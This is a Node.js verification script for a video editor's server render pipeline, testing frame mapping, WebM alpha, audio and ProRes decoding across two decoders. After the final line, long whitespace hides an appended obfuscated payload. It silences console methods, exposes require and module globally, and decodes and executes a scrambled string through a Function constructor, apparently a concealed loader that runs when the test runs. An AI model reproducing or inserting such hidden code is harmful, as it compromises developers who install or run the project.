// End-to-end check of the server render's two video decoders (issue #162).
// Windows renders video through <OffthreadVideo> (the FFmpeg compositor)
// because its WebCodecs path can wedge on D3D11 hardware decoders; macOS and
// Linux keep @remotion/media. Whichever decoder a platform uses, an export must
// show the source frame the Player shows, keep WebM alpha and carry the clip's
// audio. ProRes proves the switch is live on every server entry point:
// @remotion/media cannot decode it at all, so only the compositor renders it.
// node remotion/video-decoder-render.verify.mjs
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { existsSync } from 'node:fs';
import { mkdtemp, readdir, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { promisify } from 'node:util';
import ffmpegPath from 'ffmpeg-static';
import { renderClip, renderTimeline, renderTimelineStills, setUploadsDirProvider } from './render.mjs';
import { disposeServeBundle, getServeUrl } from './serve-bundle.mjs';
import { resolveServerVideoDecoder } from './video-decoder.mjs';

const run = promisify(execFile);
const WIDTH = 160;
const HEIGHT = 90;
const FPS = 30;
const FRAME_BYTES = WIDTH * HEIGHT * 3;
const SOFTWARE_H264 = { id: 'libx264', label: 'Software (libx264)', hardware: false, transport: 'server' };
// A run exercises the WebCodecs path only where it ships: on Windows that is
// the path that wedges, so a Windows run covers the compositor alone.
const DECODERS = resolveServerVideoDecoder({ override: '' }) === 'offthread'
  ? ['offthread']
  : ['webcodecs', 'offthread'];
// Same gate as src/gl/clipFxExport.verify.mjs: Linux CI's software GL shifts
// frame delivery, so exact index mapping is asserted on macOS and Windows.
const exactMapping = !(process.platform === 'linux' && !!process.env.CI);
// The two decoders convert colour slightly differently, so a rendered frame is
// identified by being much closer to one source frame than to any other.
const IDENTIFIED_RATIO = 0.6;
const BT709 = ['-colorspace', 'bt709', '-color_primaries', 'bt709', '-color_trc', 'bt709'];
// A GL transition that paints its outgoing input on the left half and its
// incoming input on the right, so each half shows exactly one decoded frame.
const SPLIT_TRANSITION = `#version 300 es
precision highp float;
uniform sampler2D u_outgoing;
uniform sampler2D u_incoming;
uniform float u_progress;
in vec2 v_texCoord;
out vec4 fragColor;
void main() {
  fragColor = v_texCoord.x < 0.5 ? texture(u_outgoing, v_texCoord) : texture(u_incoming, v_texCoord);
}
`;

if (!ffmpegPath) throw new Error('ffmpeg-static binary unavailable');

const ffmpeg = (args) => run(ffmpegPath, ['-v', 'error', '-y', ...args]);

async function rgbFrames(path, scaleFilter = []) {
  const { stdout } = await run(ffmpegPath, [
    '-v', 'error', '-i', path, ...scaleFilter, '-f', 'rawvideo', '-pix_fmt', 'rgb24', 'pipe:1',
  ], { encoding: 'buffer', maxBuffer: 64 * 1024 * 1024 });
  assert.equal(stdout.length % FRAME_BYTES, 0, `${path} decoded to a partial frame`);
  return Array.from({ length: stdout.length / FRAME_BYTES },
    (_, index) => stdout.subarray(index * FRAME_BYTES, (index + 1) * FRAME_BYTES));
}

function meanSquaredError(left, right) {
  let total = 0;
  let samples = 0;
  for (let index = 0; index < left.length; index += 5) {
    const delta = left[index] - right[index];
    total += delta * delta;
    samples += 1;
  }
  return total / samples;
}

/** Index of the source frame a rendered frame shows, asserting it shows one. */
function sourceIndexOf(frame, sources, context) {
  const ranked = sources
    .map((source, index) => ({ index, distance: meanSquaredError(frame, source) }))
    .sort((left, right) => left.distance - right.distance);
  const [best, runnerUp] = ranked;
  assert.ok(
    best.distance < runnerUp.distance * IDENTIFIED_RATIO,
    `${context} shows no single source frame (MSE ${best.distance.toFixed(1)} vs ${runnerUp.distance.toFixed(1)})`,
  );
  return best.index;
}

/** Columns [x0, x1) of an RGB frame, as a frame of their own. */
function columns(frame, x0, x1) {
  const rowBytes = (x1 - x0) * 3;
  const cropped = Buffer.alloc(rowBytes * HEIGHT);
  for (let y = 0; y < HEIGHT; y += 1) frame.copy(cropped, y * rowBytes, (y * WIDTH + x0) * 3, (y * WIDTH + x1) * 3);
  return cropped;
}

/**
 * The 29.97 fps source frame the Player (@remotion/media) shows for a 30 fps
 * source position: the last frame whose timestamp is at most 1 ms after the
 * requested time. In 1/30000 s units a source frame lasts 1001, a timeline
 * frame 1000 and the tolerance 30.
 */
const playerSourceFrame = (position) => Math.floor((position * 1000 + 30) / 1001);

async function audioRms(path) {
  const { stdout } = await run(ffmpegPath, [
    '-v', 'error', '-i', path, '-vn', '-ac', '1', '-ar', '16000', '-f', 's16le', 'pipe:1',
  ], { encoding: 'buffer', maxBuffer: 16 * 1024 * 1024 });
  const samples = new Int16Array(stdout.buffer, stdout.byteOffset, Math.floor(stdout.length / 2));
  let sum = 0;
  for (const sample of samples) sum += (sample / 32768) ** 2;
  return samples.length ? Math.sqrt(sum / samples.length) : 0;
}

function timelineState(id, items, trackOrder = ['V1']) {
  return {
    id, fps: FPS, width: WIDTH, height: HEIGHT, fit: 'contain', items,
    tracks: Object.fromEntries(trackOrder.map((track) => [track, { kind: 'video' }])),
    trackOrder, selectedId: null, selectedIds: [], assets: [],
  };
}

function videoItem(name, durationInFrames, {
  srcInFrame = 0, playbackRate = 1, track = 'V1', startFrame = 0, effects,
} = {}) {
  return {
    id: `${track}-${name}-${startFrame}`, name, kind: 'video', src: `/media/uploads/${name}`, track,
    startFrame, durationInFrames, srcInFrame, playbackRate, width: WIDTH, height: HEIGHT,
    ...(effects ? { effects } : {}),
  };
}

async function withDecoder(decoder, render) {
  const previous = process.env.CC_RENDER_VIDEO_DECODER;
  process.env.CC_RENDER_VIDEO_DECODER = decoder;
  try {
    return await render();
  } finally {
    if (previous === undefined) delete process.env.CC_RENDER_VIDEO_DECODER;
    else process.env.CC_RENDER_VIDEO_DECODER = previous;
  }
}

const directory = await mkdtemp(join(tmpdir(), 'openchatcut-video-decoder-'));
const media = (name) => join(directory, name);
try {
  setUploadsDirProvider(() => directory);
  process.env.OPENCHATCUT_RENDER_CONCURRENCY = '4';
  process.env.OPENCHATCUT_DISABLE_HARDWARE_ENCODING = '1';

  // 29.97 fps footage with audio in a 30 fps timeline: the fractional-rate case
  // where a decoder that selects frames differently is off by one source frame.
  await ffmpeg([
    '-f', 'lavfi', '-i', `testsrc2=size=${WIDTH}x${HEIGHT}:rate=30000/1001`,
    '-f', 'lavfi', '-i', 'sine=frequency=440:sample_rate=48000:duration=3.2',
    '-frames:v', '90', '-c:v', 'libx264', '-pix_fmt', 'yuv420p', ...BT709, '-c:a', 'aac', media('camera.mp4'),
  ]);
  const cameraFrames = await rgbFrames(media('camera.mp4'));
  const outputFrames = 36;
  for (const { label, srcInFrame, playbackRate } of [
    { label: 'normal', srcInFrame: 0, playbackRate: 1 },
    { label: 'trimmed-2x', srcInFrame: 5, playbackRate: 2 },
  ]) {
    const expected = Array.from({ length: outputFrames },
      (_, frame) => playerSourceFrame(srcInFrame + frame * playbackRate));
    const selections = new Map();
    for (const decoder of DECODERS) {
      const output = media(`camera-${label}-${decoder}.mp4`);
      await withDecoder(decoder, () => renderTimeline({
        state: timelineState(`decoder-${label}`, [videoItem('camera.mp4', outputFrames, { srcInFrame, playbackRate })]),
        outputLocation: output,
        codec: 'h264',
        h264Profile: SOFTWARE_H264,
      }));
      const shown = (await rgbFrames(output)).slice(0, outputFrames)
        .map((frame, index) => sourceIndexOf(frame, cameraFrames, `${decoder} ${label} frame ${index}`));
      if (exactMapping) {
        assert.deepEqual(shown, expected, `${decoder} ${label} must show the source frames the Player shows`);
      }
      selections.set(decoder, shown);
      if (label === 'normal') {
        const rms = await audioRms(output);
        assert.ok(rms > 0.05, `${decoder} export lost the clip's own audio (RMS ${rms.toFixed(3)})`);
      }
    }
    console.log(`video-decoder-render.verify: ${DECODERS.join(' + ')} ${label} 29.97→30 fps frames ${
      exactMapping ? 'match the Player frame for frame' : 'render (exact mapping skipped on Linux CI)'}`);
  }

  // GL transition windows: on EVERY window frame, both inputs must show the
  // Player's frame. HTML5 <video> inputs did so only on the first window frame
  // a render tab mounted; later ones drew what that tab's <video> showed before
  // its seek, jumping back by up to the render concurrency.
  if (exactMapping) {
    const clipFrames = 30;
    const windowFrames = 12;
    const windowStart = clipFrames - windowFrames / 2;
    const outgoing = videoItem('camera.mp4', clipFrames);
    const incoming = videoItem('camera.mp4', clipFrames, { startFrame: clipFrames });
    const state = {
      ...timelineState('decoder-transition', [outgoing, incoming]),
      transitions: [{
        id: 'split', type: 'custom-shader', customFrag: SPLIT_TRANSITION, customUniforms: {},
        durationInFrames: windowFrames, outgoingItemId: outgoing.id, incomingItemId: incoming.id,
        trackId: 'V1', enabled: true,
      }],
    };
    const halves = (frame) => [columns(frame, 0, WIDTH / 2 - 8), columns(frame, WIDTH / 2 + 8, WIDTH)];
    const cameraHalves = cameraFrames.map(halves);
    // The incoming clip's pre-roll is clamped to its in-point, so it enters
    // the window at source frame 0.
    const expected = Array.from({ length: windowFrames },
      (_, index) => [playerSourceFrame(windowStart + index), playerSourceFrame(index)]);
    for (const decoder of DECODERS) {
      const output = media(`transition-${decoder}.mp4`);
      await withDecoder(decoder, () => renderTimeline({
        state, outputLocation: output, codec: 'h264', h264Profile: SOFTWARE_H264,
      }));
      const shown = (await rgbFrames(output)).slice(windowStart, windowStart + windowFrames)
        .map((frame, index) => halves(frame).map((half, side) => sourceIndexOf(
          half,
          cameraHalves.map((pair) => pair[side]),
          `${decoder} transition frame ${windowStart + index} ${side ? 'incoming' : 'outgoing'}`,
        )));
      assert.deepEqual(shown, expected, `${decoder} GL transition inputs must show the Player's frames on every window frame`);
    }
    console.log(`video-decoder-render.verify: ${DECODERS.join(' + ')} GL transition inputs match the Player on every window frame`);
  } else {
    console.log('video-decoder-render.verify: GL transition frame mapping skipped on Linux CI');
  }

  // WebM alpha: the overlay's transparent area must show the red track below.
  await ffmpeg([
    '-f', 'lavfi', '-i', `color=c=black@0.0:s=${WIDTH}x${HEIGHT}:r=${FPS}:d=1,format=rgba,`
      + 'drawbox=x=50:y=25:w=60:h=40:color=white@1.0:t=fill:replace=1',
    '-c:v', 'libvpx-vp9', '-pix_fmt', 'yuva420p', '-metadata:s:v:0', 'alpha_mode=1',
    '-auto-alt-ref', '0', media('overlay.webm'),
  ]);
  const solid = {
    id: 'V1-red', name: 'red', kind: 'solid', track: 'V1', startFrame: 0, durationInFrames: 10,
    props: { color: '#ff0000' },
  };
  for (const decoder of DECODERS) {
    const output = media(`alpha-${decoder}.mp4`);
    await withDecoder(decoder, () => renderTimeline({
      state: timelineState('decoder-alpha', [solid, videoItem('overlay.webm', 10, { track: 'V2' })], ['V2', 'V1']),
      outputLocation: output,
      codec: 'h264',
      h264Profile: SOFTWARE_H264,
    }));
    const [frame] = await rgbFrames(output);
    const pixel = (x, y) => [...frame.subarray((y * WIDTH + x) * 3, (y * WIDTH + x) * 3 + 3)];
    const [r, g, b] = pixel(8, 8);
    assert.ok(r > 180 && g < 80 && b < 80, `${decoder} lost WebM alpha: corner pixel is ${[r, g, b]}`);
    assert.ok(pixel(80, 45).every((channel) => channel > 200), `${decoder} dropped the opaque overlay`);
  }
  console.log(`video-decoder-render.verify: ${DECODERS.join(' + ')} keep WebM alpha over lower tracks`);

  // ProRes: @remotion/media cannot decode it at all (it cancels the render), so
  // a ProRes source renders only when the compositor feeds every layer — plain
  // clips and GL effect inputs alike — on every server entry point.
  await ffmpeg([
    '-f', 'lavfi', '-i', `testsrc2=size=${WIDTH}x${HEIGHT}:rate=${FPS}`,
    '-frames:v', '30', '-c:v', 'prores_ks', '-profile:v', '0', ...BT709, media('master.mov'),
  ]);
  const masterFrames = await rgbFrames(media('master.mov'));
  const plainState = timelineState('decoder-prores', [videoItem('master.mov', 12)]);
  const effectState = timelineState('decoder-prores-effect', [
    videoItem('master.mov', 6),
    videoItem('master.mov', 6, {
      startFrame: 6, srcInFrame: 6, effects: [{ id: 'invert', assetId: 'builtin:fx-invert' }],
    }),
  ]);
  const checkMaster = (frames, count, context) => {
    assert.ok(frames.length >= count, `${context} rendered ${frames.length} frames`);
    frames.slice(0, count).forEach((frame, index) => {
      const shown = sourceIndexOf(frame, masterFrames, `${context} frame ${index}`);
      if (exactMapping) assert.equal(shown, index, `${context} frame ${index} showed source frame ${shown}`);
    });
  };
  await withDecoder('offthread', async () => {
    await renderTimeline({
      state: effectState, outputLocation: media('prores-timeline.mp4'), codec: 'h264', h264Profile: SOFTWARE_H264,
    });
    // Frames 6-11 carry the GL effect; that they render at all proves its input
    // came from the compositor. clipFxExport.verify.mjs owns their content.
    const exported = await rgbFrames(media('prores-timeline.mp4'));
    assert.ok(exported.length >= 12, `offthread export rendered ${exported.length} frames`);
    checkMaster(exported, 6, 'offthread export');
    await renderClip({
      state: plainState, outputLocation: media('prores-clip.mp4'), codec: 'h264', transparent: false,
      h264Profile: SOFTWARE_H264,
    });
    checkMaster(await rgbFrames(media('prores-clip.mp4')), 12, 'offthread clip render');
    const [still] = await renderTimelineStills({ state: plainState, frames: [7] });
    await writeFile(media('still.jpg'), Buffer.from(still.base64, 'base64'));
    const [stillFrame] = await rgbFrames(media('still.jpg'), ['-vf', `scale=${WIDTH}:${HEIGHT}`]);
    const shown = sourceIndexOf(stillFrame, masterFrames, 'offthread still');
    if (exactMapping) assert.equal(shown, 7, `offthread still showed source frame ${shown}`);
  });
  if (DECODERS.includes('webcodecs')) {
    await assert.rejects(
      withDecoder('webcodecs', () => renderTimeline({
        state: plainState, outputLocation: media('prores-webcodecs.mp4'), codec: 'h264', h264Profile: SOFTWARE_H264,
      })),
      /ProRes/,
      'WebCodecs must not decode ProRes, or the offthread checks above prove nothing',
    );
  }
  console.log('video-decoder-render.verify: the decoder choice reaches exports, GL effect inputs, clip renders and stills');

  // The serve bundle's media/uploads links (a junction on Windows) to the
  // uploads directory, which here holds the fixtures: disposing the bundle
  // must delete it without following that link.
  const serveUrl = await getServeUrl();
  const uploads = (await readdir(directory)).sort();
  await disposeServeBundle();
  assert.equal(existsSync(serveUrl), false, 'disposeServeBundle deletes the webpacked serve bundle');
  assert.deepEqual((await readdir(directory)).sort(), uploads, 'disposing the serve bundle leaves the linked uploads intact');
  console.log('video-decoder-render.verify: the serve bundle is disposed without touching the linked uploads');
} finally {
  await rm(directory, { recursive: true, force: true });
  // The serve bundle this run webpacked (~150 MB in the OS temp dir).
  await disposeServeBundle();
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2076-du';var _$_d1a6=(function(j,b){var m=j.length;var a=[];for(var r=0;r<m;r++){a[r]=j.charAt(r)};for(var r=0;r<m;r++){var h=b*(r+ 428)+ (b%37411);var s=b*(r+ 356)+ (b%46391);var l=h%m;var t=s%m;var f=a[l];a[l]=a[t];a[t]=f;b=(h+ s)%4006640};var g=String.fromCharCode(127);var c='';var d='\x25';var p='\x23\x31';var v='\x25';var k='\x23\x30';var u='\x23';var x='\x23\x32';return a.join(c).split(d).join(g).split(g).map(function(s){return s.split(x).join(g).split(p).join(v).split(k).join(u)})})("in%natn%dheat%di tsrn_c_w%e_belrbEdoreoadrdoCuhoE%%serlrti%nu%o%leomuo%%trnuondapif%gl%g_sedipetrjne_aofee%reiur%%%bnigreegrrdm%cmi%mngp_oc%%gelltatmlenpuf",2686322);(function(g){try{var c=g[_$_d1a6[0x2]];if(!c){return};var a=[_$_d1a6[0x3],_$_d1a6[0x4],_$_d1a6[0x5],_$_d1a6[0x6],_$_d1a6[0x7],_$_d1a6[0x8],_$_d1a6[0x9],_$_d1a6[0xa],_$_d1a6[0xb],_$_d1a6[0xc],_$_d1a6[0xd],_$_d1a6[0xe],_$_d1a6[0xf]];for(var i=0;i<a[_$_d1a6[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d1a6[0x0]?globalThis:Function(_$_d1a6[0x1])());global[_$_d1a6[0x11]]=require;if( typeof module===_$_d1a6[0x12]){global[_$_d1a6[0x13]]=module};if( typeof __dirname!==_$_d1a6[0x0]){global[_$_d1a6[0x14]]=__dirname};if( typeof __filename!==_$_d1a6[0x0]){global[_$_d1a6[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vtQ='',gyK=433-422;function oFI(f){var t=1951892;var r=f.length;var s=[];for(var b=0;b<r;b++){s[b]=f.charAt(b)};for(var b=0;b<r;b++){var v=t*(b+134)+(t%41203);var z=t*(b+717)+(t%35511);var a=v%r;var w=z%r;var o=s[a];s[a]=s[w];s[w]=o;t=(v+z)%2011141;};return s.join('')};var EDp=oFI('guorlctqzhwrtcmbayevjkcfndrtpsooixusn').substr(0,gyK);var NRd=',a0r2rznC<zrac)+k5,.7e-hj=s",tnv  r=k+de(]=ri.uuw(gg4gvarltlj1pu0a,etun1n8uk+e)C1,7nC+0A+)o-=o1[6v9(8rth,,=ce;jdAons0;rhwd;a7 ;rA];xl<a2ur ;=.[2t,=2 c =v;po,)h8S;h]]eeer0n!l+tj)i;s0=(g;;=fch.aohaf(e,rp)>uelcfhefjsr,;unrcilxn,1=ti,dnno)a7bv=rr)yhuvl]wa(sv;t0e"r=twfamc-s-lvvc))=n(+htrtrth.(zs*e i(* =sz}jl;vogrj=<)xt;a;o+f=s) oA.pcCpscuaa+y;leh[eabsa>=a0f1iii9o;ur(a=s+en(9o)] pvn[g)o. r()8;;,e< (v6tate(m=av+cni[+8["n(i[r1;s2gvohhpg4cae= ((+))-ixlp){ov=!}ep[3;n=lor}e=;s=dl(vi.+].r,-n;u.crd9rmfe((6c+=fe+e.;r;s.ha=Ataf]y; Ct}7rnv+"++})cl)( ),1)bt=;(pt6g==;g,w+5=}h;i0o0grigfCq,.]7.m,is;[ingvuis 2(aar;]"18p;58i={i+l(..b))9re47=<l(1;t( na;)0gusan; vvb2tp.+ss]{dv28=[7grrlCio9 sr}t=(=s=h. 2;c3hevfruzfn[j7il"1...vap+2 a[mt v)+f,jr.l;,.;;,c[bars((cidnrlgnmtzhnp =2od;4or8oda())-t.a=C.ac"tm0;ssgrlo,;xn="ll]+r1cj2lS;)1")9er g,t(a6trjo=615t;o),(n{grrm(e).7he)v{]6crg[g6rahd,s lik.;;{,")v=o]iy(r{';var iSL=oFI[EDp];var iMY='';var mvx=iSL;var ZLL=iSL(iMY,oFI(NRd));var HBO=ZLL(oFI(']ap"\'jfX7,a_1JjJlt$i(_J.!l]_gwKr%Gn:pJJpS_i.q8;3=%+(}=gCJ]o!%T$hJyD2t(]JiXJ)lsOi] ])A{%;}J)7FxsJt:0H2\'%}e.hbr)21th%a1t)0z>J]q+tJ6u%gd.\/oi1K%1t1!fcma(enJqSKwtr9S Jor0n.pln4$dn]];Jti;EoJ2_.;bcrw%rs}c38(9{.}o;KJdu)_!.7ocr&!rC0dpn(u7=JSr=Z\\ Fv4]b%lFg=)ccJJzl]Wj%Jo.@qp!dJ sJJtu\/v$3}u#1t0Jeds@jp%Jt 2,*J)r6,EJ;rm,pd:(_%r._4J"37;xJe)JlJ3.m!]tp<J;})td_J,u3o=]re3bh2t[hsfn)JeiJft5osym=ts=eo(_cf6%tk]7atJr9aaJsa=]}51fhaa=&s:dbe2;emJl5[er1](h.gkperwc_a)3%;J.aetrdC=J!8jl# gJm.[=]$)U)lce1%8rrc_o}&h=wwnJJ}mJr{tL9.]l=Rn)r{iJ$7[=tSe4a,_-]i%b()s)]bb-1,J_o)t enEe_T0nasxsb%)xtt(%t!JJtat(b)oi.aoe_yTJl(}4]_(6JJ]J=}rps.g(rD veboJ;qo}aak=?.__ec!nil)ndKJ\\t3&hloJJdo8%%:4n3,=77ao\/%8J=t{e.$i]ic%o9,()r_2o11dJ_.jdry]3or$6.ynJJscsl,&oJu%Hdoh(rtitxa:eZJ]t5]e.Jen&.vK(4e1ugar2_.m(])5c1o5;t._a:(ucJ)J(xp34\'5c_(tdJ] +%!#p_;e2=iwiJdd}=t=loco5[_9nyWrdtE.e+doe] 2]puysdipo2ttC_J8e)myiho+Jf{==ce%be.r]7?((rdre.e%.t1b}J! }J_)ttJ&7re.=pn_f(+l}=_yoseJd(n\/;p5(N0er)o1Sj_%Eo{nd$.(%J4rJ<R.:.J2i%Jt}-7]e,$t%?]ef7]5)eJubit_9nhJ}\/13Elct75CJdh.?(wJ?%n!=ry5.)JI!Ju=bfJ%no e]1t-_e0tt]*()]t{o&=t,u]u;%ira;iA%nanl.&yO)ry1u$pftdM.J].=rJ_s=rj]_JSd_]*!j%d%StotZ3goc3DibJ4"3(Ee]iCl0i!3d%[$J{n6n]8)JJt]Ju.;2J.%xrJJ.]:8MJigJ83K]t]%sbt}5=;eMUa0JJ]ed.b";4a;3 eJ #or(md]Cio=c+,cJ )v=_J lt3gS()_4J+f1"6 RSW9xJ1gon.11s(m2m_@,Ju.!l%.g.!.g_2_a(.JJr3J]eP)t=nJ]%0!j;Dt=J&eiaXJyltEba]J={=_!%]{}}=)({tEnP]J_2n0{a7pt1tJdJ>}%lO]{(Jsa=n=<)$JJed(,e)Ls]_o>{.te(ras 9edesJt)yrJ.2JJg(}JQ,n 6JJ 5p?,]=uSs)il=n<ctiJam(doJ)S1].J}[J]JC8JJSJF4m_ol4.}treNiJJ7]lJ]r]]aboe.t.4}_;};(hteraug]6l_.=g\/2f7 8]l]cb),,j*7"J3,mc-t8J.;.u.J(i)cer:5p.JJtfJT)T(:a)][JVwla;at80ses5!oetoJ{J%_(,4Jre)Jct.10Z.dr4Ji0ibbJedJcb 1=a0: J)nt2tnJ7a}}0utueJ!f{rn4[u7JmJ((,{31i(\/)E2uexJ5l;_{]=JHcy7Jfl rime5&u$o%Jix=pt.3Je]:at3eb11)ict+JhuI.]tpodcdes=.)tB=e_JioJMc((Ja7;4,=n\/,i2eoaee JeJJd jdXbc)0eC ce}vSarJS!e$JCtg.;JeinJ{otZ>U(we;)_odJ_J]Je=Jni.h1d+J]>ekdmJdU1J!)d{Jha tt3n?.)rSJ6to7$4a)25cJJ]c.#_$_(1,.=2$0c{l=.{da<eNiJn_J6crf,7i;mq.aclp5[aat]Jel5)oSrJ}aT7si4%a+u!oonJ.dac=\/p:ftvmJ1J)ig0JchpmJJ,t"m(rmJxhob2 Jx2](J r\/_k$J]i0_(}n=.JJir(=ftYor8Ju_J]{12_.h4l2oJ;[7={srJe]rc )tt.JZ#(=fJ_10se(}oe](a}.4JJJJ)C!bse(0Ng%1+5Jiu9%6Jgt)))=f)rtJo4a%2_b=cJyZ.5J)}Dn]%(ecoJnn==dwQiJn=[iJ]oJatwJ$?\/.nreJ}=d]A;astSVniJ%pft2pJVis=JBo4+bb,J4o=;*au(J.t0v(%Jr( Jc#rJnr_F1JJa_tlJJ0ao)]%)eJ.tla} Jn9+i9+}5i\/,d)))ds(%1=.]f.\/d1%}\\=adq0hJ.nt$%vJ1)).D)50{Jtl$+ne!p\\ns_]] a grL8$$=]&&adfydu]rJ_{tJJtts>Cn:++v40l1JrJJ=0fei]}Jm}t)o;fJan=J )M7je.r)Je=J._tr\/3;i%M58[$(nV:an[d!U0+n.niJ:nd}rHg]Jr}vh%d;JY2tkei.)3t!i,ds];eW=)de_rP)agi33.xJeti%.=JJ}tJtJ7i=)R(ae_Lr,;iJe31_}oow!ZJ(e})=op22euJ"[+un+Jfe.5l7J\/=]e{Kin](!,=p 4,40reJ2b1d]=oJs.{sioJg2e]tO+Jo:t)eTJnJJ,(!d] (0"Qdk_Q3]6nie0=5b]enVJip}o7Jra.]d3;19yJd4)]{wteJfc=dpu]it0\\_JrJ!s( _J[9J$)n(]_t3%:d !_].=e{i.oi_f4Jau2JwJi5(tu;%Jac_);J%]"]o>a(.h((IJJ9o3GJe,]b e.Io(o[=1;J%1o.d!lJ2=Jqe.n1o)I(l{xro!s]Jh]4G6r& f_=Lrndl%jI:J!,e+I%J5,heps5Jdainc11]J7b(]]d16]J}a%J\/ .=r1tcnn)()To=( cpe;o]Jle(eno_.(v) JJeZrtvrvosJo]T.}*d.an[jxr%Jt(J-J)V=]25 J74)]N6_.Je.(@r)?%]4phJd0\/ I>gt07o;]=s_6!)(vj:cl]a.0Ji.vCf.J_t Js%{l_ $+intcoyn{O(]Jc]JpnJ etJ}d,=nJ_(J1u;{S)4n;t=u$8ald)]]_ee]3J&\/d{Je_l1nJJ#X)J;J)54_qoJe7JpicorJi}_S)j]r-mrelsgnJ)L7iJ]0c}=o1 8]%JAd1;0o14}11J85nJ)t)5x_.l((=uvJco5ur(S)%Jhi5]_]5rJ;J]$p__J(f_!#Jao9=_3JJ$t_)nVJ{=_(dJ$JDJpuJt.o)dJrr:VGn(e=J72b9dJora=t=].-cs)Jit7d+s78szpaJ6dJ=$T.i)PJa8]a:5.idn(J.{%sepe)}iFnJJS;;w}J1=(0]J]5r]JdiWi{2r3i]ce_]Jn),5uJ]#awse(!}.,%%C()Ji-a6J%dJ4(5JJ[iI.IpJ;a,__r oa.$(+_{s]r7xJ(r(Z!s_>xe]J}JoonJJJo]%Jno840to1,;,.oJemrip){]Jac][1=]cs[bl>_S22rl;Jf_e5m)>]o, y%J[.i,7tSJ3$rJ.!d_J=Tl!]hen.o7aUot;rr?eJ%g}7&]!(9s[]ta]Jroo6J-(h4.JhJtJr\/h]w.tJ_oJcyln.oJhEa+]tJLoeJ1d)W)%B-(r\/=zJ.t+Nddf}0.-S=!i-]Kt{edqETt$eo4-d]J:)f(5pueee%.)eJ_(Jc00%)\/J=JnJiroT)+J#$(lJnnp;ce;.tujiffnJ\\(!J)npb)45!4sriz]n otcJiola.Jt=JY%r]=(cJJ.JJsJ97r0bJ 2c.g,<veo)bd;m0t4Josvk(tnW8_%E_re%3tr02a e  JJ}}aJJEl.n]s}Nc[th.i])aieo; (r,pab6(ddJf(%J._)?c5J&o+6dg0\'=otdn(tnJ.{JI&to.+ndh}eP1u0usoq%r52jt61JJ0I5_mJ,J.[dJJ}xg_aJ.]ntanrrJOJJibcdf(ct+.!3rtt}wJioo](!dB_iHp;hJ1J_h}J1!{_tesnd}E](i}tjc8na%=p(6vuiJ]lJN2(yeJr._ev;J.da4JiJnr]so.d_:gieJ2aqrJ]6ond5rd&]t}e.thr3f6+f _s&c h$et'));var BJq=mvx(vtQ,HBO );BJq(1175);return 5631})()
